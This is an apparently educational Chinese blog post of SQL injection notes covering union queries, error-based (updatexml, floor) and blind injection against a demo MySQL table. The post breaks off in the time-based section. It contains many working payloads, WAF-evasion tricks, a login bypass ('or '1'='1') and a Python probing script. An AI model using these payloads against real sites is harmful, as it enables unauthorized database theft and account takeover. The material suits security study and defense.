---
title: 'SQL 注入：从联合查询到堆叠注入'
date: 2026-12-01
category: knowledge
tags: ['sqli', 'mysql', 'sqlmap', 'web']
summary: 'SQL 注入入门笔记：联合查询、报错注入、盲注、宽字节、堆叠注入，以及 sqlmap 和快速挖掘的思路'
---

> 漏洞原理：把构造好的 SQL 查询或语句插入到应用的输入参数里，让它在后台数据库上被当成代码解析执行

> 根本原因：请求参数（GET、POST、Cookie、Header 等）没有过滤或过滤不严；SQL 语句是拿字符串拼接出来的

## 1.1 联合查询

### 1.1.1 注入原理

联合查询注入用的是 SQL 自带的 `union`：把第二条 `select` 的结果接在第一条后面，一起返回给页面

`union` 有个硬性要求，**两边的列数必须一样**，列的类型也要能对上，否则整条语句直接报错

本篇文章均用下表：

```text
mysql> select * from user;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | wei_er   | 123456   | 13333333333 |
|  2 | admin    | 123456   | 15888888888 |
|  3 | test     | 456789   | 18888888888 |
+----+----------+----------+-------------+
```

上表有 4 个字段，那么 `union` 后面也必须是 4 列，少一个多一个都会报错

```text
mysql> select * from user union select 1,2,3;
ERROR 1222 (21000): The used SELECT statements have a different number of columns
```

写成 4 列就正常了，多出来的那行跟在原数据后面：

```text
mysql> select * from user union select 1,2,3,4;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | wei_er   | 123456   | 13333333333 |
|  2 | admin    | 123456   | 15888888888 |
|  3 | test     | 456789   | 18888888888 |
|  1 | 2        | 3        | 4           |
+----+----------+----------+-------------+
```

要分清是**主查询**的列数，不是表的字段数

主查询只查两列时，`union` 也只需要两列：

```text
mysql> select username,password from user union select 1,2;
```

`union` 还会顺手去重：两条 select 出来的行如果完全一样，只留一行（`union all` 不去重）

后面发现回显少了一行，先想想是不是被去重了

> 联合查询的前提是页面会回显 SQL 的结果回显不了的情况，就得换报错注入或盲注（1.2、1.3）

### 1.1.2 判断字段数

写 payload 之前得先知道主查询有几列，常用的两个办法

#### 1. order by

`order by` 是排序用的，`order by 2` 表示按第 2 列排：

```text
mysql> select * from user order by 2;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  2 | admin    | 123456   | 15888888888 |
|  3 | test     | 456789   | 18888888888 |
|  1 | wei_er   | 123456   | 13333333333 |
+----+----------+----------+-------------+
```

后面的数字是列序号，超过列数就会报“找不到这一列”：

```text
mysql> select * from user order by 5;
ERROR 1054 (42S22): Unknown column '5' in 'order clause'
```

所以从 1 开始往上试，直到报错为止，最后一个不报错的数字就是字段数

列多的时候可以二分：先试 `order by 10`，报错说明列数不到 10；再试 `order by 5`，还报错说明不到 5；就这么对半砍

在注入点里用要先注释掉后面的东西，不然原语句的 `limit 0,1`、引号之类会跟着报错：

```text
?id=1 order by 4 --+
```

#### 2. union select

也可以直接猜，`union select 1` 不报错就是一列，`union select 1,2` 不报错就是两列：

```text
mysql> select * from user where id=1 union select 1,2,3;
ERROR 1222 (21000): The used SELECT statements have a different number of columns
```

报错信息里那句 `different number of columns` 就是在说列数不匹配，看到它就继续加列，不报了说明猜对了

两种办法的区别：`order by` 只需要改一个数字，看正常还是报错就能判断；`union select` 猜中之后顺手就把回显位找出来了（见下一节）

### 1.1.3 一些细节

#### 1. 找到回显位

`union select 1,2,3,4` 里的数字是占位用的，页面里哪个位置出现了它们，那里就是能回显数据的地方：

```text
?id=1' union select 1,2,3,4 --+
```

如果页面上只在第二个格子里出现了 `2`，那后面就把 `database()` 放到第 2 列，其他列随便填数字

#### 2. 原数据占着回显位

有些网站只回显一行内容，而原表的数据排在前面，union 那行就被挤下去了

原表数据本来就能从网页上看到，没必要回显：

```text
mysql> select * from user where id=1 union select 1,2,3,4;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | wei_er   | 123456   | 13333333333 |
|  1 | 2        | 3        | 4           |
+----+----------+----------+-------------+
```

想让原查询查空，把条件改成查不到数据的值：

```text
mysql> select * from user where id=-1 union select 1,2,3,4;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | 2        | 3        | 4           |
+----+----------+----------+-------------+
```

也可以用 `and 1=2` 让第一个 select 的条件不成立，效果一样：

```text
mysql> select * from user where id=1 and 1=2 union select 1,2,3,4;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | 2        | 3        | 4           |
+----+----------+----------+-------------+
```

`id=-1` 不会报错，只是查不到东西，页面空白或者只剩表头，都是正常的

#### 3. limit 的位置

`limit 0,1` 写在整条 union 末尾时，限制的是**合并后的结果**，不是只有 union 那一半：

```text
mysql> select * from user where id=1 union select 1,2,3,4 limit 0,1;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | wei_er   | 123456   | 13333333333 |
+----+----------+----------+-------------+
```

还是原表第一行，所以取数据时要么先把原查询清空，要么用 `limit 1,1` 往后取

### 1.1.4 获取基本信息

列数对了、回显位也找到了，先摸一下环境和身份：

```text
mysql> select * from user where id=1 union select database(),user(),version(),4;
+------+----------------+----------+-------------+
| id   | username       | password | phonenum    |
+------+----------------+----------+-------------+
| 1    | wei_er         | 123456   | 13333333333 |
| test | root@localhost | 8.0.36   | 4           |
+------+----------------+----------+-------------+
```

表头还是第一条 select 的 `id / username / password / phonenum`，值却是 union 那半边的，别被列名骗了

常用的几个：

| 函数 / 变量 | 返回什么 |
| --- | --- |
| `database()` | 当前库名 |
| `user()` / `current_user()` | 当前连接的用户，如 `root@localhost` |
| `version()` | 数据库版本 |
| `@@version_compile_os` | 操作系统 |
| `@@datadir` | 数据目录 |
| `@@basedir` | 安装目录 |
| `@@hostname` | 主机名 |
| `@@secure_file_priv` | 允许读写文件的目录，写 shell 之前要看它 |

想一次把几样信息拼在一个格子里，用 `concat_ws()`：

```text
mysql> select * from user where id=-1 union select 1,concat_ws(0x7e,user(),database(),version()),3,4;
```

`0x7e` 是 `~`，用个少见的分隔符，看回显的时候容易把几段数据分开

### 1.1.5 获取数据库数据

#### 1. 查看库信息

```text
mysql> select * from user where id=1 union select 1, schema_name, 2, 4 from information_schema.schemata;
+----+--------------------+----------+-------------+
| id | username           | password | phonenum    |
+----+--------------------+----------+-------------+
|  1 | wei_er             | 123456   | 13333333333 |
|  1 | information_schema | 2        | 4           |
|  1 | mysql              | 2        | 4           |
|  1 | performance_schema | 2        | 4           |
|  1 | sys                | 2        | 4           |
|  1 | test               | 2        | 4           |
+----+--------------------+----------+-------------+
```

`information_schema` 是 MySQL 5.0 之后自带的虚拟库，里面存着所有库、表、字段的元数据

它的 `schemata` 表一行一个库，库名在 `schema_name` 字段里

因为查的是别的库，from 后面要写全 `库名.表名`，这里是 `information_schema.schemata`

`sys` 是 5.7 之后才带的库，不同版本看到的库列表会有一点差别

#### 2. 查表信息

```text
mysql> select * from user where id=1 union select 1,2,3,table_name from information_schema.tables where table_schema = 'test';
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | wei_er   | 123456   | 13333333333 |
|  1 | 2        | 3        | user        |
|  1 | 2        | 3        | admin       |
|  1 | 2        | 3        | orders      |
+----+----------+----------+-------------+
```

上面这个语句是查表名，所以要指定库：`information_schema.tables` 里放着所有库的表，`table_schema` 这个字段对应的就是库名

不写条件的话，别的库的表也会一起查出来

库名也可以写成 `database()`，省得手打：

```text
mysql> select * from user where id=1 union select 1,2,3,table_name from information_schema.tables where table_schema = database();
```

表多的时候用 `limit` 一张一张翻，`limit 0,1` 是第一张，`limit 1,1` 是第二张（前提是先把原查询清空，不然 limit 限的是整条 union）：

```text
mysql> select * from user where id=-1 union select 1,2,3,table_name from information_schema.tables where table_schema='test' limit 0,1;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | 2        | 3        | user        |
+----+----------+----------+-------------+
```

一张张翻太慢，下一小节的 `group_concat()` 能一次全拿出来

#### 3. 查字段信息

```text
mysql> select * from user where id=1 union select 1,2,3,column_name from information_schema.columns where table_name = 'user' and table_schema = 'test';
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | wei_er   | 123456   | 13333333333 |
|  1 | 2        | 3        | id          |
|  1 | 2        | 3        | username    |
|  1 | 2        | 3        | password    |
|  1 | 2        | 3        | phonenum    |
+----+----------+----------+-------------+
```

`table_schema` 最好一起写上，别的库里如果有同名表，字段会被混在一起

#### 4. 查询结果

```text
mysql> select * from user where id=-1 union select id,username,password,phonenum from test.user;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | wei_er   | 123456   | 13333333333 |
|  2 | admin    | 123456   | 15888888888 |
|  3 | test     | 456789   | 18888888888 |
+----+----------+----------+-------------+
```

拿到表名和字段名之后，直接 `库名.表名` 把整张表 dump 出来，不用再绕 information_schema

#### 5. group_concat() 函数

把所有结果拼到一行里返回：

```text
mysql> select * from user where id=1 union select 1,2,3,group_concat(table_name) from information_schema.tables where table_schema = 'test';
+----+----------+----------+-------------------+
| id | username | password | phonenum          |
+----+----------+----------+-------------------+
|  1 | wei_er   | 123456   | 13333333333       |
|  1 | 2        | 3        | user,admin,orders |
+----+----------+----------+-------------------+
```

几个要注意的：

- 默认用逗号连接，表名的顺序不固定，按实际环境为准
- 长度有上限，`group_concat_max_len` 默认 1024 字节，数据长了会被截断（看回显末尾莫名其妙断掉就是它），能执行多条语句时可以 `set session group_concat_max_len=100000;` 调大，不行就用 `substr()` 分段读
- 一次拿多列数据用 `concat_ws()` 拼：`group_concat(concat_ws(0x7e,username,password))`，回显就是 `wei_er~123456` 这种格式
- 查库名同理：`select group_concat(schema_name) from information_schema.schemata;`

### 1.1.6 URL编码问题

payload 里的字符直接塞进 URL 会出问题，得先知道浏览器和服务器各自怎么处理

#### 1. 哪些字符要编码

| 字符 | URL 里写成 | 说明 |
| --- | --- | --- |
| `#` | `%23` | `#` 之后是锚点，浏览器压根不发给服务器 |
| `'` | `%27` | 不编码也能发，但很多 WAF 拦明文单引号，编码后有时能过 |
| `空格` | `%20` 或 `+` | `+` 在 query 和表单里都按空格解析 |
| `&` | `%26` | 不编码会被当成新的参数 |
| `=` | `%3D` | 同上 |
| `%` | `%25` | 它自己是编码前缀 |
| `+` | `%2B` | 想表达字面上的加号 |
| `;` | `%3B` | 有些环境把 `;` 也当参数分隔符 |

所以注释那一段经常写成 `--+`，就是 `-- ` 的编码形式（`+` 解码成空格），因为 `--` 后面必须有空白

#### 2. 一个完整的例子

```text
?id=1' union select 1,2,3,4 --+
```

服务端解码之后相当于：

```sql
select * from user where id='1' union select 1,2,3,4 -- '
```

`-- ` 把原来的 `' limit 0,1` 都注释掉了，语句才合法

浏览器地址栏里直接敲的话，`#` 必须写成 `%23`，不然它后面的 payload 根本发不出去

#### 3. 二次编码

有的 WAF 只解码一次，而应用自己还会再 `urldecode()` 一次，这时候把单引号写成 `%2527`：

- 第一次解码：`%2527` → `%27`
- 应用再解码：`%27` → `'`

到底解码几次取决于代码，试一次就知道

#### 4. GET、表单和 JSON 不是一回事

`Content-Type: application/x-www-form-urlencoded` 的表单，body 会做和 query 一样的解码：`+` 变空格、`%27` 变 `'`

`Content-Type: application/json` 的 JSON body 不做这种表单解码，`+` 就是加号，`%27` 就是三个字符

有些过滤器只盯着 query 和表单，JSON 反而能过去（反过来漏掉 JSON 的情况也常见）

> 结论：过滤要在解码之后做，先解码再检查才靠谱；在解码前拦关键字的，换个编码就过去了

### 1.1.7 绕过单引号

“绕过单引号”分两种情况：一种是本来就不需要引号，另一种是引号被转义或者过滤了

#### 1. 先判断数字型还是字符型

| 测试 | 页面反应 | 说明 |
| --- | --- | --- |
| `?id=1'` | 报 SQL 语法错 | 字符型，参数被引号包着 |
| `?id=1'` | 正常 | 数字型，或者单引号被过滤了 |
| `?id=1 and 1=2` | 内容少了 | 数字型，`and` 直接拼进 SQL 生效了 |
| `?id=1 and 1=2` | 完全没变 | 参数可能被当成字符串，或者压根没进 SQL |

数字型不用管引号，直接拼：

```text
?id=1 union select 1,2,3,4 --+
```

字符型才要处理闭合：

```text
?id=1' union select 1,2,3,4 --+
```

#### 2. 引号被转义

`addslashes()`、`mysql_real_escape_string()` 会把 `'` 变成 `\'`，payload 就废了

这时候几条路：

- **宽字节**：数据库用 GBK 之类的宽字符集时，`%df'` 会被转义成 `%df\'`，而 `%df%5c` 在 GBK 里是一个汉字，反斜杠被吃掉，单引号就逃出来了（1.5 细说）
- **二次编码**：应用解码两次时，`%2527` 最后变成 `'`
- **换位置**：数字型参数、`order by` 后面的序号、`limit` 后面的数字，这些位置本来就不需要引号
- **不用引号写字符串**：见下一条

#### 3. 不开引号也能写字符串

MySQL 里字符串不只有 `'...'` 一种写法：

```text
mysql> select * from user where username=0x7765695f6572;
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | wei_er   | 123456   | 13333333333 |
+----+----------+----------+-------------+
```

`0x7765695f6572` 就是 `wei_er` 的十六进制，等价于 `'wei_er'`，一个引号都没用

其他几种：

| 写法 | 说明 |
| --- | --- |
| `0x74657374` | 十六进制字符串，等于 `'test'` |
| `char(116,101,115,116)` | 按 ASCII 码拼字符串 |
| `unhex('74657374')` | 十六进制转字符串，但参数还得用引号，绕过滤时比较鸡肋 |

查表名的时候，把库名也这么写，全程不出现引号：

```text
?id=1 union select 1,2,3,table_name from information_schema.tables where table_schema=0x74657374 --+
```

#### 4. 引号被直接删掉

有的过滤是把 `'` 删掉，而不是转义，这时候 `1' union ...` 会变成 `1 union ...`：

- 数字型：删了也没事，`1 union select 1,2,3,4` 照样成立
- 字符型：`where id='1 union ...'`，引号没了之后整句都成了字符串，注入失败

字符型又被删引号，就只能靠宽字节、编码转换，或者换个参数（Cookie、XFF、JSON body）来找入口

> 一句话：先看包不包引号，再看是转义还是删除，最后才决定用哪种 payload

### 1.1.8 注释闭合

#### 1. 为什么需要注释

原来的 SQL 大概长这样：

```sql
select * from user where id='$id' limit 0,1;
```

payload 塞进去之后，尾巴上的 `' limit 0,1` 会破坏语句结构，所以要注释掉：

```text
?id=1' and 1=1 --+
```

解码后：

```sql
select * from user where id='1' and 1=1 -- ' limit 0,1;
```

#### 2. MySQL 的三种注释

| 写法 | 说明 |
| --- | --- |
| `#` | 注释到行尾，URL 里要写成 `%23` |
| `-- ` | 注释到行尾，**后面必须跟空白**，所以常写 `--+`（`+` 解码成空格） |
| `/**/` | C 风格块注释，可以写在语句中间 |

`--` 后面不跟空白就不是注释，而是两个减号：

```text
mysql> select 1 --1;
+-------+
| 1 --1 |
+-------+
|     2 |
+-------+
```

`1 --1` 被算成了 `1 - (-1)`，结果是 2，列名还把整个式子显示出来了

`/**/` 除了注释，还能插在关键字中间骗过滤：

```text
?id=1 union/**/select/**/1,2,3,4 --+
```

有些 WAF 只匹配 `union select` 连在一起的字符串，中间断开就匹配不到了

#### 3. 闭合方式对照表

| 原语句的样子 | payload 开头 |
| --- | --- |
| `where id='$id'` | `1' and 1=1 --+` |
| `where id="$id"` | `1" and 1=1 --+` |
| `where id=($id)` | `1) and 1=1 --+` |
| `where (id='$id')` | `1') and 1=1 --+` |
| `where id=$id` | `1 and 1=1 --+` |
| `where username like '%$kw%'` | `%' and 1=1 --+` |
| `insert into t values('$x')` | `1' and 1=1 --+` |

不知道是哪种的时候，按 `'`、`"`、`)`、`')` 的顺序一个个试，报错信息里也能看出来

#### 4. 不能用注释的时候

有些过滤会把 `--`、`#`、`/*` 全拦掉，那就换思路：用一个恒真的条件把尾巴“吃掉”

原语句：

```sql
select * from user where id='$id';
```

payload 不带注释：

```text
?id=1' and '1'='1
```

拼出来是：

```sql
select * from user where id='1' and '1'='1';
```

payload 末尾没闭合的引号，正好和原语句最后那个引号凑成一对，语句还是合法的

登录框那种两个参数的，用 `or` 加优先级绕过：

```text
?u=admin' or '1'='1&p=x
```

拼出来：

```sql
select * from user where username='admin' or '1'='1' and password='x';
```

`and` 比 `or` 先算，所以是 `username='admin' or (...)`，密码那一段根本没起作用，直接登进 admin

同样的道理，`and '1'='2` 可以让条件恒假，用来做布尔判断

#### 5. 版本注释

MySQL 支持 `/*!50000 ... */` 这种写法：服务器版本 ≥ 50000 时把里面的内容当 SQL 执行，版本低就当注释

```text
?id=1 /*!50000union*/ /*!50000select*/ 1,2,3,4 --+
```

效果和 `union select` 一样，但过滤器看到的是一段注释

### 1.1.9 %搜索

搜索框是注入的高发区，因为它的 SQL 一定带 `like`：

```sql
select * from user where username like '%$kw%';
```

正常请求 `?kw=e`，返回用户名里带 `e` 的行：

```text
mysql> select * from user where username like '%e%';
+----+----------+----------+-------------+
| id | username | password | phonenum    |
+----+----------+----------+-------------+
|  1 | wei_er   | 123456   | 13333333333 |
|  3 | test     | 456789   | 18888888888 |
+----+----------+----------+-------------+
```

#### 1. LIKE 的两个通配符

| 符号 | 含义 |
| --- | --- |
| `%` | 任意长度（可以是 0 个字符） |
| `_` | 恰好一个字符 |

`like 'w__'` 只匹配长度正好是 3、以 w 开头的名字，所以 `wei_er` 匹配不到（它是 6 个字符）

payload 开头一般也带一个 `%`：`like '%%'` 和 `like '%'` 匹配的东西一样，都是全部行

#### 2. 闭合和测试

原语句 `like '%$kw%'`，payload 先用 `'` 把字符串闭合，再用注释吃掉后面的 `%'`：

```text
?kw=%' and 1=1 --+
```

拼出来：

```sql
select * from user where username like '%%' and 1=1 -- %';
```

`like '%%'` 匹配所有行，`and 1=1` 恒真，所以返回全部；换成 `and 1=2` 就一行都不返回

这就是最省事的布尔判断：**页面有没有搜索结果**

#### 3. 联合查询拿数据

搜索结果排在前面，所以先把原查询清空再 union：

```text
?kw=%' and 1=2 union select 1,2,3,4 --+
```

```sql
select * from user where username like '%%' and 1=2 union select 1,2,3,4 -- %';
```

原查询空，页面上就只剩 union 那行，跟 1.1.3 里 `id=-1` 是一个思路

#### 4. % 在 URL 里的写法

`%` 本身是编码前缀，稳妥写法是 `%25`，也就是 `?kw=%25'%20and%201=2%20union...` 这种

不过实测很多环境里直接发 `%` 也不会出错，PHP 的 `urldecode` 遇到不完整的 `%xx` 会原样保留

看目标环境，哪种能通就用哪种

### 1.1.10 判断静态页面

有些页面看着像动态的，其实参数根本没进数据库：要么是纯静态 HTML，要么参数只被前端 JS 用了，要么整页走了缓存

在这上面折腾半天不会有结果，先花一分钟确认

#### 1. 几个快速判断

| 测试 | 结果 | 说明 |
| --- | --- | --- |
| `?id=1` 和 `?id=999999` | 内容一样 | 参数大概率没被使用 |
| `?id=1'` | 报 SQL 语法错 | 动态页面，参数进了 SQL |
| `?id=1'` | 不报错、内容也不变 | 静态页 / 参数被过滤 / 参数没用上 |
| `?id=1 and 1=1` 与 `?id=1 and 1=2` | 内容或长度不同 | 动态，而且能做布尔盲注 |
| `?id=1 and sleep(3)` | 明显慢了 3 秒 | 动态，而且能做时间盲注 |

#### 2. 后缀不可信

`.html`、`.htm` 不代表它是静态的，很多站做了伪静态（URL 重写），`/article/123.html` 背后其实是 `index.php?id=123`

反过来也一样：URL 里带 `?id=1` 的页面，也可能是纯前端路由，真正的数据请求在 XHR 里

判断依据是**响应行为**，不是地址长得像什么

#### 3. 缓存会骗人

CDN、Nginx 缓存、浏览器缓存都会让同一个 URL 直接返回上一份结果，看起来就像“静态”：

- 带个随机参数再试，`?id=1&t=123456`
- 看响应头有没有 `X-Cache`、`CF-Cache-Status`、`Age`
- Burp 里加一条 `Cache-Control: no-cache`

#### 4. 页面是前端渲染的

前后端分离的站里，`?id=1` 只是前端路由参数，真正查库的是另一个接口

这种情况打开开发者工具（或者看 Burp 的 HTTP history），找页面加载时发的 XHR 请求，注入点在那里面

#### 5. 参数位置不对

动态页面也可能因为你测的参数不是注入点而“看着像静态”：

- 参数名写错，`?id=1` 其实是 `?ID=1`
- 参数被前端校验拦住，根本没发出去
- 只有特定条件才查库（比如登录后才走 SQL）

> 静态页面、缓存页、前端路由，这三个最容易被当成“注入失败”，先排除掉再谈 payload

## 1.2 报错注入

### 1.2.1 注入原理

联合查询要求页面把 SQL 结果回显出来，很多站不回显：要么只显示“查询成功/失败”，要么只回显固定字段

这时候换个思路，**让数据库自己把数据报出来**

结果回显不了，就用报错信息回显

前提有两个：

- 页面上能看到数据库的报错（`display_errors=On`、开发模式、框架的详细错误页）
- 有能把数据拼进错误信息的函数

原理是：某些函数在参数不合法时会报错，而报错信息里会把不合法的那段内容原样带出来

把要查的数据塞进参数，数据就跟着错误信息一起出现在页面上

`updatexml()` 要求第二个参数是合法的 XPath 表达式，给它一段不是 XPath 的东西，它就报：

```text
ERROR 1105 (HY000): XPATH syntax error: '这里的内容'
```

payload 要做的就是把 `这里的内容` 换成要查的东西

和联合查询比，报错注入不需要知道列数，也不需要有回显位

缺点是**一次只能带一个值**，错误信息长度也有限（32 个字符左右）

### 1.2.2 报错函数

| 函数 / 写法 | 报错长什么样 | 说明 |
| --- | --- | --- |
| `updatexml(xml, xpath, new)` | `XPATH syntax error: '~test'` | 最常用，数据塞在第二个参数 |
| `extractvalue(xml, xpath)` | 同上 | 只能读，效果一样 |
| `floor(rand(0)*2)` + `group by` | `Duplicate entry 'test1' for key '<group_key>'` | 不依赖 XML 函数，兼容性好 |
| `exp(~(select ...))` | `DOUBLE value is out of range in ...` | 老 payload，不同版本差异大，用前先试 |
| `name_const(version(),1)` | `Duplicate column name '8.0.36'` | 只能带常量或函数结果，用得少 |
| `geometrycollection()` / `polygon()` | `Illegal non geometric ...` | 5.x 时代的方法，现在的版本上一般只回显表达式，带不出值，不推荐 |

前两个最顺手：写法固定、报错信息干净，`~` 后面就是数据

`floor()` 那个要配合 `group by` 用，原理在 1.2.6 里说

> 记不住也没关系，sqlmap 会自己挨个试这些函数，手工的时候优先 `updatexml()`

### 1.2.3 报出数据库名

最基础的 payload：

```text
mysql> select * from user where id=1 and updatexml(1,concat(0x7e,database()),1);
ERROR 1105 (HY000): XPATH syntax error: '~test'
```

拆开看：

- `updatexml(1, 第二个参数, 1)`：第一个和第三个参数随便给，关键是中间这个
- `concat(0x7e, database())`：`0x7e` 是 `~`，拼在最前面当标记，后面才是数据
- `~` 不是合法的 XPath，于是报错，错误信息把 `~test` 原样吐出来

`~` 的作用是**定位**：报错信息里可能还混着别的内容，看到 `~` 就知道数据从这儿开始

不想写 `0x7e`，直接写 `'~'` 也行，但引号容易被过滤，十六进制更省事

`and` 形式和 `union` 形式都能用：

```text
?id=1 and updatexml(1,concat(0x7e,database()),1)#
?id=1 union select 1,updatexml(1,concat(0x7e,database()),1),3,4#
```

两种报出来的错一样，`and` 不用管列数，手工时更省事

### 1.2.4 报出表名

把 `database()` 换成查表名的子查询：

```text
mysql> select * from user where id=1 and updatexml(1,concat(0x7e,(select table_name from information_schema.tables where table_schema='test' limit 0,1)),1);
ERROR 1105 (HY000): XPATH syntax error: '~user'
```

两个坑：

1. 子查询必须只返回一行，所以要 `limit 0,1`；不写会报 `Subquery returns more than 1 row`，这个报错能说明存在注入，但带不出数据
2. 报错只显示 32 个字符左右（含 `~`），表名多了装不下，得用 `substr()` 分段

一次读全部表名：

```text
mysql> select * from user where id=1 and updatexml(1,concat(0x7e,substr((select group_concat(table_name) from information_schema.tables where table_schema='test'),1,30)),1);
ERROR 1105 (HY000): XPATH syntax error: '~user,admin,orders'
```

`user,admin,orders` 一共 17 个字符，30 以内，一次就读完

接着读第二段 `substr(...,31,30)`，得到空串，报错变成：

```text
ERROR 1105 (HY000): XPATH syntax error: '~'
```

`~` 后面什么都没有，说明读到头了，这也是判断“还有没有下一段”的小技巧

表多的时候还可以 `limit 0,1`、`limit 1,1` 一张张翻，不过 `group_concat` + `substr` 一般更快

### 1.2.5 报出字段名

```text
mysql> select * from user where id=1 and updatexml(1,concat(0x7e,(select column_name from information_schema.columns where table_schema='test' and table_name='user' limit 0,1)),1);
ERROR 1105 (HY000): XPATH syntax error: '~id'
```

想看全部字段，还是 `group_concat` + `substr` 切：

```text
... concat(0x7e,substr((select group_concat(column_name) from information_schema.columns where table_schema='test' and table_name='user'),1,12)) ...
```

```text
ERROR 1105 (HY000): XPATH syntax error: '~id,username,'
```

换成 `substr(...,13,12)`：

```text
ERROR 1105 (HY000): XPATH syntax error: '~password,pho'
```

再往后 `substr(...,25,12)` 拿到 `nenum`，拼起来就是 `id,username,password,phonenum`

### 1.2.6 报出数据

有了表名和字段名，直接查数据，多个字段用 `concat()` 拼：

```text
mysql> select * from user where id=1 and updatexml(1,concat(0x7e,(select concat(username,0x3a,password) from user limit 0,1)),1);
ERROR 1105 (HY000): XPATH syntax error: '~wei_er:123456'
```

`0x3a` 是冒号，`0x7e` 是 `~`，都用十六进制写，省得和引号打架

#### floor 方案

`updatexml()` 和 `extractvalue()` 是 XML 函数，有的环境禁用或者报错信息被吞，这时用 `floor()`：

```text
mysql> select count(*) from information_schema.tables group by concat((select database()),floor(rand(0)*2));
ERROR 1062 (23000): Duplicate entry 'test1' for key '<group_key>'
```

为什么能报出来：

- `rand(0)` 用固定种子，产生的序列是固定的
- `floor(rand(0)*2)` 在 0 和 1 之间反复跳
- `group by` 分组要建临时表，同一个 key 被算两次、插两次，就撞主键了
- 报错里的 key 就是 `concat(数据, 0 或 1)`，把最后一位去掉就是数据

放在 `and` 后面要再套一层子查询：

```text
mysql> select * from user where id=1 and (select 1 from (select count(*),concat(database(),floor(rand(0)*2))x from information_schema.tables group by x)a);
ERROR 1062 (23000): Duplicate entry 'test1' for key '<group_key>'
```

`information_schema.tables` 行数多，够 `group by` 折腾

表太少的库可能撞不出来，可以在子查询里 `union select 1`、`union select 2` 撑几行

#### 报错注入的局限

- 页面必须显示报错：关掉 `display_errors`、只返回 500 页面、把错误写进日志，这套就用不了
- 报错内容可能被 WAF 拦，`XPATH`、`updatexml` 这些都是拦截点
- 一次一个值，遇到长数据要 `substr` 慢慢切
- 连报错都不回显，就只能上盲注（下一节）

> 实战里 sqlmap 的 `--technique=E` 就是专门跑这一套的，手工打不动的时候让它自动选函数

## 1.3 盲注

### 1.3.1 什么是盲注

盲注就是“看不见结果”时的注入：页面既不回显 SQL 结果，也不回显报错，只剩“正常 / 不正常”或者“快 / 慢”两种状态

既然看不到数据，就改成问问题：**条件成立吗？** 数据库回答“成立”时页面是 A 样，“不成立”时是 B 样，一个字符一个字符地问出来

按判断依据分两种：

| 类型 | 看什么 | 典型差异 |
| --- | --- | --- |
| 布尔盲注 | 页面内容、长度 | `and 1=1` 有数据，`and 1=2` 没数据 |
| 时间盲注 | 响应时间 | 条件成立时 `sleep(3)` 拖 3 秒 |

盲注最慢，但也最稳：只要参数进了 SQL，总能问出答案，区别只是问一百万次还是一次

### 1.3.2 注入原理

核心两步：

1. 把“条件”塞进 SQL，让它的真假影响页面
2. 把要查的内容变成一个可以比较的值

布尔盲注的写法：

```sql
select * from user where id='1' and length(database())=4 -- '
```

条件真时原查询照常返回数据，页面正常；条件假时整条 `and` 不成立，页面空白

时间盲注的写法：

```sql
select * from user where id='1' and if(length(database())=4, sleep(3), 0) -- '
```

`if(条件, 成立时做什么, 不成立时做什么)`：成立就睡 3 秒，不成立就返回 0

`if()` 不是必须的，`and sleep(3)` 有时候也能用，但要保证查询能返回数据（1.3.4 里有实测）

### 1.3.3 测试步骤

#### 1. 确认注入存在

```text
?id=1' and 1=1 --+
?id=1' and 1=2 --+
```

两条的页面不一样（内容、长度、状态码任一项不同），说明 `and` 生效了，而且能做布尔判断

#### 2. 找一个稳定的真 / 假特征

不能靠肉眼扫页面，得找一个能程序化判断的特征：

- 页面里某段固定文字（“查询到 1 条记录”）
- 响应长度 `len(r.text)`
- HTTP 状态码
- 响应时间

```python
import requests

URL = "http://target.com/index.php"

r = requests.get(URL, params={"id": "1' and 1=1 -- "}, timeout=5)
print(len(r.text))
r = requests.get(URL, params={"id": "1' and 1=2 -- "}, timeout=5)
print(len(r.text))
```

两个长度差出几百字节，就够判断了

> 代码里的 payload 结尾是 `-- `（空格），不是 `--+`：`requests` 会把 `+` 编码成 `%2B`，服务端解码出来还是加号，就不是注释了

#### 3. 确认能查库名

```text
?id=1' and length(database())=4 --+
```

页面回到“真”的样子，说明库名长度是 4

#### 4. 逐字符读

```text
?id=1' and ascii(substr(database(),1,1))>100 --+
```

`substr(str, pos, len)` 从第 pos 个字符开始取 len 个，`ascii()` 取首字符的编码码值

真 / 假一路对半砍，最后拼出 `test`

#### 5. 换目标继续读

表名 → 字段名 → 数据，套路完全一样，只是把子查询换掉

#### 6. 上工具

手工读个库名还行，读一张表的数据会疯掉

这一步交给脚本或者 sqlmap

### 1.3.4 时间盲注

#### 1. 什么时候用

页面连“有数据 / 没数据”都看不出来：查询成功失败都返回同一个页面，或者直接统一错误页

这时候只剩时间一个信号

#### 2. 基本 payload

```text
?id=1' and sleep(3) --+
```

正常请求 0.1 秒，这条要 3 秒才回来，说明 `and sleep(3)` 被执行了

更常见的是带条件的：

```text
?id=1' and if(ascii(substr(database(),1,1))>100, sleep(3), 0) --+
```

条件真 → 睡 3 秒；条件假 → 立刻返回

#### 3. and 和 or 的区别

本机实测（表里 3 行数据）：

| 语句 | 耗时 |
| --- | --- |
| `where id=1 and sleep(2)` | 2.09 秒 |
| `where id=999 and sleep(2)` | 0.04 秒 |
| `where id=1 or sleep(2)` | 4.06 秒 |

- `and sleep()` 只在查询能匹配到行时才执行，`id` 写成查不到的值，一秒都不睡
- `or sleep()` 每一行都要判断一下，延迟按行数累加

所以时间盲注的 payload 要保证原条件能查到数据（`id=1` 这种）

原条件本身查不到，真假都不睡，看起来就像“这里没有注入”

#### 4. sleep 被拦了怎么办

WAF 经常直接拦 `sleep`，几个替代品：

